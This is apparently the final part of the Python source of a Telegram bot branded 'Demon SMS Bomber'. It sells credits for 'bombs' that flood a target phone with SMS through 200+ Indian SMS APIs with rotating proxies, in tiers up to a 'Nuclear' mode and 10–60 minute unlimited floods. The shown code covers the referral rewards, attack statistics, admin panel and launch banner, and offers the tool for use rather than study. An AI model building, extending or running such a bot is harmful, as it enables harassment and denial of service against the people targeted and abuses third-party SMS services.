@bot.message_handler(func=lambda m: m.text == "👥 𝐑𝐞𝐟𝐞𝐫𝐫𝐚𝐥𝐬")
def referrals_handler(message):
    uid = str(message.from_user.id)
    ur  = referrals.get(uid, 0)
    rl  = f"https://t.me/{BOT_USERNAME}?start={uid}"
    pa  = int(min(ur,20)/20*20)
    pb  = int(min(ur,50)/50*20)
    bot.send_message(message.chat.id, add_footer(
        "👥 <b>REFERRAL SYSTEM</b>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"📊 Refs: <code>{ur}</code>  💰 Earned: <code>{ur*5} credits</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"🔓 API Access {ur}/20\n[<code>{'█'*pa+'░'*(20-pa)}</code>]\n\n"
        f"🤖 Free Bot {ur}/50\n[<code>{'█'*pb+'░'*(20-pb)}</code>]\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "<code>1 ref  ➜  5 credits</code>\n"
        "<code>2 ref  ➜  10 credits (1 Bomb / 10 min Unlimited)</code>\n"
        "<code>20 ref ➜  API Access</code>\n"
        "<code>50 ref ➜  Free Bot  </code>\n"
        f"🔗 <b>Your Link:</b>\n<code>{rl}</code>"
    ), disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == "📈 𝐌𝐲 𝐒𝐭𝐚𝐭𝐬")
def stats_handler(message):
    uid  = str(message.from_user.id)
    ud   = users.get(uid, {})
    uc   = get_user_credits(uid)
    ur   = referrals.get(uid, 0)
    bmbs = ud.get("total_bombs", 0)
    sms  = ud.get("total_sms",   0)
    jnd  = datetime.fromtimestamp(ud.get("joined", time.time())).strftime("%d %b %Y")
    rank = ("👑 Owner"     if is_owner(message.from_user.id) else
            "🛡️ Admin"    if is_admin(message.from_user.id) else
            "🥇 Destroyer" if bmbs>50 else
            "🥈 Warrior"   if bmbs>20 else "🥉 Recruit")
    cd   = "♾️ Unlimited" if is_owner(message.from_user.id) else str(uc)
    bd   = "♾️ Unlimited" if is_owner(message.from_user.id) else str(uc//10)
    bot.send_message(message.chat.id, add_footer(
        "📈 <b>YOUR STATS</b>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"👤 Name:    <code>{ud.get('first_name','N/A')}</code>\n"
        f"🆔 ID:      <code>{uid}</code>\n"
        f"📅 Joined:  <code>{jnd}</code>\n"
        f"🏅 Rank:    <code>{rank}</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"💰 Credits: <code>{cd}</code>\n"
        f"💣 Bombs:   <code>{bd}</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"🎯 Attacks: <code>{bmbs}</code>\n"
        f"📨 SMS:     <code>{sms}</code>\n"
        f"👥 Refs:    <code>{ur}</code>"
    ))

@bot.message_handler(func=lambda m: m.text == "📊 𝐃𝐚𝐬𝐡𝐛𝐨𝐚𝐫𝐝")
def dashboard_handler(message):
    uid = str(message.from_user.id)
    ud  = users.get(uid, {})
    uc  = get_user_credits(uid)
    ur  = referrals.get(uid, 0)
    rl  = f"https://t.me/{BOT_USERNAME}?start={uid}"
    pa  = int(min(ur,20)/20*20)
    pb  = int(min(ur,50)/50*20)
    cd  = "♾️" if is_owner(message.from_user.id) else str(uc)
    bd  = "♾️" if is_owner(message.from_user.id) else str(uc//10)
    bot.send_message(message.chat.id, add_footer(
        "📊 <b>LIVE DASHBOARD</b>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"👤 {ud.get('first_name','User')}  🆔 <code>{uid}</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"💰 Credits: <code>{cd}</code>  💣 Bombs: <code>{bd}</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"🔓 API Access {ur}/20\n[<code>{'█'*pa+'░'*(20-pa)}</code>]\n\n"
        f"🤖 Free Bot {ur}/50\n[<code>{'█'*pb+'░'*(20-pb)}</code>]\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"🔗 Ref Link:\n<code>{rl}</code>"
    ), disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == "ℹ️ 𝐇𝐞𝐥𝐩 & 𝐆𝐮𝐢𝐝𝐞")
def help_handler(message):
    bot.send_message(message.chat.id, add_footer(
        "ℹ️ <b>HELP & GUIDE</b>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"🇮🇳 India SMS  — {len(INDIA_SMS_APIS)} APIs, proxy rotation\n"
        "<code>💣 Normal 100 / ⚡ Premium 200 / ☢️ Nuclear ALL</code>\n"
        "<code>🔥 Unlimited — bomb for 10–60 minutes!</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "<b>Credits:</b>\n"
        "<code>New users  → 50 free</code>\n"
        "<code>1 referral → 5 credits</code>\n"
        "<code>2 referrals→ 10 credits = 10 min Unlimited</code>\n"
        "<code>Shortener  → 200 credits</code>\n"
        "<code>10 credits → 1 bomb</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "⏳ Cooldown: 60s between attacks\n"
        f"📞 Support: {DEVELOPER_USERNAME}"
    ))

# ─── OWNER & ADMIN PANEL ──────────────────────────────────────────

@bot.message_handler(commands=['owner'])
def owner_command(message):
    if not is_owner(message.from_user.id):
        bot.send_message(message.chat.id, add_footer("❌ Owner only!")); return
    bot.send_message(message.chat.id, add_footer(
        "👑 <b>OWNER PANEL</b>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"👥 Users:  <code>{len(users)}</code>\n"
        f"⛔ Banned: <code>{len(banned_users)}</code>\n"
        f"🛡️ Admins: <code>{ADMIN_IDS}</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "♾️ <b>Unlimited credits & no cooldown</b>\n"
        "/addadmin [id] | /removeadmin [id] | /admin"
    ), reply_markup=admin_menu_keyboard())

@bot.message_handler(commands=['addadmin'])
def add_admin_command(message):
    if not is_owner(message.from_user.id):
        bot.send_message(message.chat.id, add_footer("❌ Owner only!")); return
    parts = message.text.split()
    if len(parts) < 2:
        bot.send_message(message.chat.id, add_footer("Usage: /addadmin USER_ID")); return
    try:
        nid = int(parts[1])
        if nid not in ADMIN_IDS: ADMIN_IDS.append(nid)
        bot.send_message(message.chat.id, add_footer(f"✅ Admin added: <code>{nid}</code>"))
        try: bot.send_message(nid, add_footer("🛡️ <b>You are now an ADMIN!</b>\n/admin to open your panel."))
        except Exception: pass
    except ValueError:
        bot.send_message(message.chat.id, add_footer("❌ Invalid ID!"))

@bot.message_handler(commands=['removeadmin'])
def remove_admin_command(message):
    if not is_owner(message.from_user.id):
        bot.send_message(message.chat.id, add_footer("❌ Owner only!")); return
    parts = message.text.split()
    if len(parts) < 2:
        bot.send_message(message.chat.id, add_footer("Usage: /removeadmin USER_ID")); return
    try:
        rid = int(parts[1])
        if rid == OWNER_ID:
            bot.send_message(message.chat.id, add_footer("❌ Cannot remove owner!")); return
        if rid in ADMIN_IDS: ADMIN_IDS.remove(rid)
        bot.send_message(message.chat.id, add_footer(f"✅ Removed admin <code>{rid}</code>"))
    except ValueError:
        bot.send_message(message.chat.id, add_footer("❌ Invalid ID!"))

@bot.message_handler(commands=['admin'])
def admin_command(message):
    if not is_admin(message.from_user.id):
        bot.send_message(message.chat.id, add_footer("❌ Admins only!")); return
    tb  = sum(u.get("total_bombs",0) for u in users.values())
    ts  = sum(u.get("total_sms",0)   for u in users.values())
    lbl = "👑 OWNER PANEL" if is_owner(message.from_user.id) else "🛡️ ADMIN PANEL"
    bot.send_message(message.chat.id, add_footer(
        f"<b>{lbl}</b>\n"
        f"👥 Users: <code>{len(users)}</code>  ⛔ Banned: <code>{len(banned_users)}</code>\n"
        f"💰 Credits: <code>{sum(credits.values())}</code>\n"
        f"💣 Attacks: <code>{tb}</code>  📨 SMS: <code>{ts}</code>"
    ), reply_markup=admin_menu_keyboard())

@bot.message_handler(func=lambda m: m.text == "📊 𝐁𝐨𝐭 𝐒𝐭𝐚𝐭𝐬" and is_admin(m.from_user.id))
def admin_stats_handler(message):
    tb = sum(u.get("total_bombs",0) for u in users.values())
    ts = sum(u.get("total_sms",0)   for u in users.values())
    bot.send_message(message.chat.id, add_footer(
        "📊 <b>BOT STATS</b>\n"
        f"👥 Users: <code>{len(users)}</code>  ⛔ Banned: <code>{len(banned_users)}</code>\n"
        f"🛡️ Admins: <code>{len(ADMIN_IDS)}</code>\n"
        f"💰 Credits: <code>{sum(credits.values())}</code>\n"
        f"👥 Refs: <code>{sum(referrals.values())}</code>\n"
        f"💣 Attacks: <code>{tb}</code>  📨 SMS: <code>{ts}</code>"
    ))

@bot.message_handler(func=lambda m: m.text == "👤 𝐔𝐬𝐞𝐫 𝐈𝐧𝐟𝐨" and is_admin(m.from_user.id))
def admin_user_info_handler(message):
    msg = bot.send_message(message.chat.id, add_footer("🔍 Enter User ID:"))
    bot.register_next_step_handler(msg, process_user_info)

def process_user_info(message):
    if message.text and message.text.startswith('/'): return
    uid = message.text.strip()
    if uid in users:
        ud = users[uid]; uc = get_user_credits(uid); ur = referrals.get(uid, 0)
        bot.send_message(message.chat.id, add_footer(
            "👤 <b>USER INFO</b>\n"
            f"🆔 <code>{uid}</code>  @{ud.get('username','N/A')}\n"
            f"👤 {ud.get('first_name','N/A')}\n"
            f"📅 {datetime.fromtimestamp(ud.get('joined',time.time())).strftime('%Y-%m-%d %H:%M')}\n"
            f"💰 Credits: <code>{uc}</code>  👥 Refs: <code>{ur}</code>\n"
            f"💣 Attacks: <code>{ud.get('total_bombs',0)}</code>  📨 SMS: <code>{ud.get('total_sms',0)}</code>\n"
            f"⛔ Banned: <code>{'Yes' if uid in banned_users else 'No'}</code>  "
            f"🛡️ Admin: <code>{'Yes' if (uid.isdigit() and int(uid) in ADMIN_IDS) else 'No'}</code>"
        ))
    else:
        bot.send_message(message.chat.id, add_footer("❌ User not found!"))

@bot.message_handler(func=lambda m: m.text == "💰 𝐀𝐝𝐝 𝐂𝐫𝐞𝐝𝐢𝐭𝐬" and is_admin(m.from_user.id))
def admin_add_credits_handler(message):
    msg = bot.send_message(message.chat.id, add_footer("💰 Enter <code>UserID:Amount</code>"))
    bot.register_next_step_handler(msg, process_add_credits)

def process_add_credits(message):
    if message.text and message.text.startswith('/'): return
    try:
        uid, amt = message.text.strip().split(':'); amount = int(amt)
        if amount <= 0 or uid not in users: raise ValueError
        add_credits(uid, amount)
        bot.send_message(message.chat.id, add_footer(f"✅ +{amount} → <code>{uid}</code>  New: <code>{get_user_credits(uid)}</code>"))
        try: bot.send_message(int(uid), add_footer(f"🎁 Admin sent <code>{amount}</code> credits!\nBalance: <code>{get_user_credits(uid)}</code>"))
        except Exception: pass
    except Exception:
        bot.send_message(message.chat.id, add_footer("❌ Format: <code>UserID:Amount</code>"))

@bot.message_handler(func=lambda m: m.text == "🎁 𝐁𝐮𝐥𝐤 𝐂𝐫𝐞𝐝𝐢𝐭𝐬" and is_admin(m.from_user.id))
def admin_bulk_credits_handler(message):
    msg = bot.send_message(message.chat.id, add_footer("🎁 Amount for ALL users:"))
    bot.register_next_step_handler(msg, process_bulk_credits)

def process_bulk_credits(message):
    try:
        amt = int(message.text.strip()); cnt = 0
        for uid in users: add_credits(uid, amt); cnt += 1
        bot.send_message(message.chat.id, add_footer(f"✅ Gave {amt} credits to {cnt} users!"))
    except Exception:
        bot.send_message(message.chat.id, add_footer("❌ Invalid amount!"))

@bot.message_handler(func=lambda m: m.text == "⛔ 𝐁𝐚𝐧 𝐔𝐬𝐞𝐫" and is_admin(m.from_user.id))
def admin_ban_user_handler(message):
    msg = bot.send_message(message.chat.id, add_footer("⛔ Enter User ID to ban:"))
    bot.register_next_step_handler(msg, process_ban_user)

def process_ban_user(message):
    uid = message.text.strip()
    try:
        if int(uid) in ADMIN_IDS:
            bot.send_message(message.chat.id, add_footer("❌ Cannot ban an admin!")); return
    except Exception: pass
    if uid in banned_users:
        bot.send_message(message.chat.id, add_footer("⚠️ Already banned!")); return
    banned_users.append(uid); save_db("banned", banned_users)
    bot.send_message(message.chat.id, add_footer(f"⛔ Banned <code>{uid}</code>"))

@bot.message_handler(func=lambda m: m.text == "✅ 𝐔𝐧𝐛𝐚𝐧 𝐔𝐬𝐞??" and is_admin(m.from_user.id))
def admin_unban_user_handler(message):
    msg = bot.send_message(message.chat.id, add_footer("✅ Enter User ID to unban:"))
    bot.register_next_step_handler(msg, process_unban_user)

def process_unban_user(message):
    uid = message.text.strip()
    if uid in banned_users:
        banned_users.remove(uid); save_db("banned", banned_users)
        bot.send_message(message.chat.id, add_footer(f"✅ Unbanned <code>{uid}</code>"))
    else:
        bot.send_message(message.chat.id, add_footer("❌ Not in ban list!"))

@bot.message_handler(func=lambda m: m.text == "➕ 𝐀𝐝𝐝 𝐀𝐝𝐦𝐢𝐧" and is_admin(m.from_user.id))
def add_admin_btn_handler(message):
    if not is_owner(message.from_user.id):
        bot.send_message(message.chat.id, add_footer("❌ Only OWNER can add admins!")); return
    msg = bot.send_message(message.chat.id, add_footer("➕ Enter User ID to promote:"))
    bot.register_next_step_handler(msg, process_add_admin_btn)

def process_add_admin_btn(message):
    try:
        nid = int(message.text.strip())
        if nid not in ADMIN_IDS: ADMIN_IDS.append(nid)
        bot.send_message(message.chat.id, add_footer(f"✅ Admin added: <code>{nid}</code>"))
        try: bot.send_message(nid, add_footer("🛡️ <b>You are now ADMIN!</b>\n/admin"))
        except Exception: pass
    except ValueError:
        bot.send_message(message.chat.id, add_footer("❌ Invalid ID!"))

@bot.message_handler(func=lambda m: m.text == "📢 𝐁𝐫𝐨𝐚𝐝𝐜𝐚𝐬𝐭" and is_admin(m.from_user.id))
def admin_broadcast_handler(message):
    msg = bot.send_message(message.chat.id, add_footer("📢 Enter broadcast message:"))
    bot.register_next_step_handler(msg, process_broadcast)

def process_broadcast(message):
    sent = fail = 0
    for uid in list(users.keys()):
        try: bot.send_message(int(uid), f"📢 <b>BROADCAST</b>\n\n{message.text}"); sent += 1; time.sleep(0.05)
        except Exception: fail += 1
    bot.send_message(message.chat.id, add_footer(f"✅ Sent: {sent}  ❌ Failed: {fail}"))

@bot.message_handler(func=lambda m: m.text == "🔙 𝐌𝐚𝐢𝐧 𝐌𝐞𝐧𝐮" and is_admin(m.from_user.id))
def admin_back_handler(message):
    bot.send_message(message.chat.id, add_footer("🔙 Main Menu"),
                     reply_markup=main_menu_keyboard(message.from_user.id))

@bot.message_handler(func=lambda m: True)
def default_handler(message):
    bot.send_message(message.chat.id, add_footer("❓ Not recognized. Use menu or /start"),
                     reply_markup=main_menu_keyboard(message.from_user.id))

# ─── LAUNCH ────────────────────────────────────────────────────────

print(f"""
╔══════════════════════════════════════════════════╗
║     𝐃𝐄𝐌𝐎𝐍 𝐒𝐌𝐒 𝐁𝐎𝐌𝐁𝐄𝐑 — 𝐏𝐑𝐄𝐌𝐈𝐔𝐌 𝐄𝐃𝐈𝐓𝐈𝐎𝐍        ║
║     🇮🇳 200+ INDIA SMS + 🔥 UNLIMITED BOMB      ║
║     {datetime.now().strftime('%Y-%m-%d  %H:%M:%S')}                ║
╚══════════════════════════════════════════════════╝

✅ LOADED:
 ├ 🇮🇳  India SMS   : {len(INDIA_SMS_APIS)} APIs
 ├ 🌐  Proxies      : {len(PROXY_LIST)} rotating
 ├ 🔥  Unlimited    : 10–60 min  (10cr/10min)
 ├ 💣  Normal       : 100 SMS    (10 cr)
 ├ ⚡  Premium      : 200 SMS    (10 cr)
 ├ ☢️  Nuclear      : {len(INDIA_SMS_APIS)} SMS     (10 cr)
 ├ 👑  Owner        : {OWNER_ID}
 ├ 🛡️  Admins       : {ADMIN_IDS}
 └ 💰  Referral     : 5cr/ref (2 refs = 10cr)

🔧 UI UPGRADES (KEEPING ALL APIS):
 ├ Premium emojis & bold fonts
 ├ Inline tier selection
 ├ Fancy progress bars & cooldown
 ├ Dashboard with live stats
 └ Professional menu layout

🤖 BOT: @{BOT_USERNAME}
""")

bot.infinity_polling(timeout=60, long_polling_timeout=60)